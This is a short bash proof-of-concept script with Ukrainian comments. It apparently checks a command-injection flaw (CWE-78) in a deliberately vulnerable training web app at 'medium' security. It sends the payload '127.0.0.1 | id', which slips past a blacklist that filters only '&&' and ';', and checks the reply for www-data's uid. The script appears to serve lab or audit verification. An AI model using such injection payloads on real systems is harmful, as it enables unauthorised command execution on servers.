#!/usr/bin/env bash
# V-02 CWE-78/184: обхід чорного списку, рівень medium (фільтрує '&&' та ';').
set -euo pipefail; cd "$(dirname "$0")"; source ./_lib.sh
JAR=$(mktemp); trap 'rm -f "$JAR"' EXIT
login "$JAR"; set_level "$JAR" medium
# Чорний список НЕ містить '|' → конвеєр проходить.
PAYLOAD='127.0.0.1 | id'
echo "[V-02] POST exec ip='$PAYLOAD'  (security=medium; обхід '|' повз чорний список &&/;)"
RESP=$(curl -s -b "$JAR" --data-urlencode "ip=$PAYLOAD" --data-urlencode "Submit=Submit" "$BASE/vulnerabilities/exec/")
echo "$RESP" | sed -n '/<pre>/,/<\/pre>/p' | sed 's/<[^>]*>//g'
if echo "$RESP" | grep -q 'uid=33(www-data)'; then echo "[V-02] ПІДТВЕРДЖЕНО: чорний список medium обійдено"; else echo "[V-02] не відтворено (ймовірно, виправлено)"; exit 1; fi
